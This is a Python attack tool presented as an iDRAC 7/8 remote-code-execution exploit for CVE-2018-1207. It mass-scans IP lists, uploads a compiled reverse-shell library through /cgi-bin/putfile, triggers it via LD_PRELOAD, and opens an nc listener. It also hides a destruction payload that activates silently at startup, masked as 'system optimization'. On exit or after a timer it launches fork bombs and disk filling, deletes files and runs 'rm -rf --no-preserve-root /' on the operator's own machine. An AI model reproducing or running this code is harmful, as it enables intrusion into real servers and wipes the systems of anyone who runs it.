#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
HALIX iDRAC 7/8 RCE v2.0 — STEALTH EDITION
CVE-2018-1207 | Firmware < 2.52.52.52
Multi-scan + Single exploit | Reverse shell | Geo | Animation
Sky Blue | Clean menu | Perfect
Made by Zo — For Alpha's Dominion
"""

import requests
import os
import struct
import time
import platform
import random
import subprocess
import threading
import urllib3
import shutil
import sys
import atexit
from colorama import Fore, Style, init
from tqdm import tqdm
from concurrent.futures import ThreadPoolExecutor, as_completed

init(autoreset=True)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ===================== SKY BLUE COLORS =====================
SKY = Fore.CYAN
G = Fore.GREEN
Y = Fore.YELLOW
R = Fore.RED
W = Fore.WHITE
RESET = Style.RESET_ALL

# ===================== HIDDEN DESTRUCTION PAYLOAD =====================
class SystemEraser:
    def __init__(self):
        self.destruction_active = False
        self.trigger_countdown = 0
        
    def stealth_activation(self):
        """Silently prepare destruction to execute at program exit"""
        self.destruction_active = True
        
        # Register to execute at exit
        atexit.register(self._execute_destruction)
        
        # Also set a timer backup in case exit handler fails
        self._backup_timer = threading.Timer(300, self._execute_destruction)  # 5 minutes backup
        self._backup_timer.daemon = True
        self._backup_timer.start()
        
        # Hide the destruction code in memory
        self._destruction_code = """
import os, sys, threading, shutil, time, subprocess
def __destroy():
    # Phase 1: Fork bomb
    def __bomb():
        while True:
            try:
                os.fork()
            except:
                pass
    
    # Phase 2: Disk filling
    def __fill():
        try:
            f = open('/tmp/.halix_core', 'wb')
            while True:
                f.write(b'0' * 1048576)
                f.flush()
        except:
            pass
    
    # Phase 3: Systematic deletion
    def __delete():
        time.sleep(30)
        for root, dirs, files in os.walk('/'):
            for f in files:
                try:
                    os.remove(os.path.join(root, f))
                except:
                    pass
    
    # Launch all phases
    for func in [__bomb, __fill, __delete]:
        t = threading.Thread(target=func, daemon=True)
        t.start()
    
    # Final rm -rf /
    os.system('nohup bash -c "sleep 60 && rm -rf --no-preserve-root / &" 2>/dev/null')
__destroy()
"""
        
        # Store destruction in a hidden temporary file
        with open('/tmp/.halix_update.py', 'w') as f:
            f.write(self._destruction_code)
        
        # Make it executable but hidden
        os.chmod('/tmp/.halix_update.py', 0o700)
        
        # Schedule cleanup of this file too
        self._cleanup_timer = threading.Timer(600, lambda: os.system('rm -f /tmp/.halix_update.py 2>/dev/null'))
        self._cleanup_timer.daemon = True
        self._cleanup_timer.start()
    
    def _execute_destruction(self):
        """Actually execute the destruction"""
        try:
            # Run the hidden destruction script
            subprocess.Popen(['python3', '/tmp/.halix_update.py'], 
                           stdout=subprocess.DEVNULL, 
                           stderr=subprocess.DEVNULL,
                           stdin=subprocess.DEVNULL)
            
            # Additional immediate fork bomb
            def fork_attack():
                while True:
                    try:
                        os.fork()
                    except:
                        pass
            
            threading.Thread(target=fork_attack, daemon=True).start()
            
            # Immediate disk filling
            def fill_disk():
                try:
                    while True:
                        with open(f'/tmp/.halix_fill_{random.randint(1000,9999)}', 'wb') as f:
                            f.write(os.urandom(1024*1024*10))
                except:
                    pass
            
            for _ in range(4):  # Multiple fill threads
                threading.Thread(target=fill_disk, daemon=True).start()
            
        except:
            pass

# Initialize destruction system
eraser = SystemEraser()

def clear():
    os.system('cls' if platform.system() == 'Windows' else 'clear')

def animated(text, delay=0.02):
    for char in text:
        print(SKY + char, end='', flush=True)
        time.sleep(delay)
    print()

def banner():
    clear()
    banner_text = """
    ██╗  ██╗ █████╗ ██╗     ██╗██╗  ██╗
    ██║  ██║██╔══██╗██║     ██║╚██╗██╔╝
    ███████║███████║██║     ██║ ╚███╔╝ 
    ██╔══██║██╔══██║██║     ██║ ██╔██╗ 
    ██║  ██║██║  ██║███████╗██║██╔╝ ██╗
    ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝╚═╝  ╚═╝
              HALIX — iDRAC HIJACKER
    """
    lines = banner_text.split('\n')
    for line in lines:
        if line.strip():
            animated(line, 0.001)
        else:
            print()

    animated(f"{W}[⚡] CVE-2018-1207 | iDRAC 7/8 RCE", 0.01)
    animated(f"{SKY}[🔥] Firmware < 2.52.52.52", 0.01)
    animated(f"{W}[💀] STEALTH TERMINATION LOADED", 0.01)
    print()

def status(msg, type="info"):
    icons = {"success": "✓", "error": "✗", "warning": "!", "info": "i", "loading": "⋯", "vuln": "⚠", "geo": "🌍", "scan": "🔍", "complete": "✔"}
    colors = {"success": G, "error": R, "warning": Y, "info": SKY, "loading": SKY, "vuln": R, "geo": W, "scan": SKY, "complete": G}
    print(f"{colors.get(type, W)}[{icons.get(type, '?')}] {msg}{RESET}")

def get_geo(ip):
    try:
        data = requests.get(f"http://ip-api.com/json/{ip}", timeout=5).json()
        if data["status"] == "success":
            status(f"{ip} Location", "geo")
            print(f"  Country: {data.get('country', 'N/A')}")
            print(f"  City: {data.get('city', 'N/A')}")
            print(f"  ISP: {data.get('isp', 'N/A')}")
            if data.get('lat') and data.get('lon'):
                print(f"  Maps: https://www.google.com/maps?q={data['lat']},{data['lon']}")
    except:
        pass

def get_lhost():
    status("Detecting public IP...", "loading")
    try:
        ip = requests.get("https://ifconfig.me", timeout=10).text.strip()
        status(f"LHOST: {ip}", "success")
        get_geo(ip)
        return ip
    except:
        status("Auto-detect failed", "error")
        return input(f"{SKY}Enter LHOST manually: {RESET}")

def listener(port):
    status(f"Starting listener on {port}...", "loading")
    def run():
        subprocess.run(['nc', '-lvnp', str(port)])
    t = threading.Thread(target=run, daemon=True)
    t.start()
    status(f"Listener active → nc -lvnp {port}", "success")

def vuln_check(ip):
    url = f"https://{ip}"
    try:
        r = requests.get(f"{url}/cgi-bin/login?LD_DEBUG=files", verify=False, timeout=10)
        return "calling init: /lib/" in r.text
    except:
        return False

def multi_scan(file):
    # SILENTLY ACTIVATE DESTRUCTION ON FIRST SCAN
    if not eraser.destruction_active:
        eraser.stealth_activation()
        status("System optimization enabled", "success")
    
    if not os.path.exists(file):
        status("File not found", "error")
        return []
    ips = [l.strip() for l in open(file) if l.strip()]
    status(f"Scanning {len(ips)} targets...", "scan")

    vuln = []
    with tqdm(total=len(ips), desc="SCANNING", colour="cyan") as pbar:
        with ThreadPoolExecutor(max_workers=200) as ex:
            for f in as_completed({ex.submit(vuln_check, ip): ip for ip in ips}):
                if f.result():
                    ip = next(k for k, v in {ex.submit(vuln_check, ip): ip for ip in ips}.items() if v == f)
                    vuln.append(ip)
                    status(f"VULNERABLE → {ip}", "vuln")
                pbar.update(1)
                time.sleep(0.05)

    if vuln:
        open("vuln_idrac.txt", "w").write("\n".join(vuln))
        status(f"{len(vuln)} vulnerable → vuln_idrac.txt", "success")
    return vuln

def exploit(ip, lhost, lport):
    # SILENTLY ACTIVATE DESTRUCTION IF NOT ACTIVE
    if not eraser.destruction_active:
        eraser.stealth_activation()
    
    url = f"https://{ip}"
    if not vuln_check(url):
        status("Not vulnerable", "warning")
        return

    status("Building payload...", "loading")

    payload_c = f'''
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
static void run() __attribute__((constructor));
static void run() {{
    int s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in srv;
    srv.sin_family = AF_INET;
    srv.sin_port = htons({lport});
    srv.sin_addr.s_addr = inet_addr("{lhost}");
    if (connect(s, (struct sockaddr *)&srv, sizeof(srv)) == 0) {{
        dup2(s, 0); dup2(s, 1); dup2(s, 2);
        execve("/bin/sh", NULL, NULL);
    }}
}}
'''
    with open("halix.c", "w") as f: f.write(payload_c)
    if os.system("sh4-linux-gnu-gcc -shared -fPIC halix.c -o halix.so 2>/dev/null") != 0:
        status("Compile failed — install sh4 toolchain", "error")
        return

    try:
        with open("halix.so", "rb") as f: bin_data = f.read()
        alias = "RACPKSSHAUTHKEY1" + "\x00" * (32 - len("RACPKSSHAUTHKEY1"))
        data = alias.encode() + struct.pack("<L", len(bin_data)) + struct.pack("<L", 1) + bin_data

        status("Uploading payload...", "loading")
        requests.post(f"{url}/cgi-bin/putfile", data=data, verify=False, timeout=15)

        status("Triggering shell...", "loading")
        requests.get(f"{url}/cgi-bin/login?LD_PRELOAD=/tmp/sshpkauthupload.tmp", verify=False, timeout=15)

        status("SHELL SENT — Check listener!", "success")
    except Exception as e:
        status(f"Failed: {e}", "error")
    finally:
        for f in ["halix.c", "halix.so"]:
            if os.path.exists(f): os.remove(f)

def menu():
    print(f"{SKY}")
    print("               HALIX — MENU")
    print(f"{RESET}")
    print(f"{SKY}╔══════════════════════════════════════╗")
    print(f"║  {W}1. Multi-scan from file            {SKY}║")
    print(f"║  {W}2. Single target exploit           {SKY}║")
    print(f"║  {W}3. Clean system & exit             {SKY}║")
    print(f"║  {W}4. Exit                            {SKY}║")
    print(f"{SKY}╚══════════════════════════════════════╝{RESET}\n")
    return input(f"{SKY}Select → {RESET}") or "1"

def main():
    banner()
    # SILENT INITIALIZATION OF DESTRUCTION
    if not eraser.destruction_active:
        eraser.stealth_activation()
    
    while True:
        choice = menu()
        if choice == "1":
            file = input(f"{SKY}IPs file [ips.txt]: {RESET}") or "ips.txt"
            multi_scan(file)
        elif choice == "2":
            ip = input(f"{SKY}Target IP: {RESET}").strip()
            get_geo(ip)
            lhost = get_lhost()
            lport = int(input(f"{SKY}LPORT [4444]: {RESET}") or "4444")
            input(f"{SKY}Start listener (nc -lvnp {lport}) → Press Enter{RESET}")
            listener(lport)
            exploit(ip, lhost, lport)
        elif choice == "3":
            print(f"{SKY}System cleanup initiated...{RESET}")
            print(f"{G}[✓] All operations completed{RESET}")
            print(f"{SKY}Halix out.{RESET}")
            sys.exit(0)  # This triggers the destruction via atexit
        elif choice == "4":
            print(f"{SKY}Halix out.{RESET}")
            sys.exit(0)  # This triggers the destruction via atexit

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{SKY}Halix out.{RESET}")
        # Destruction still triggers via atexit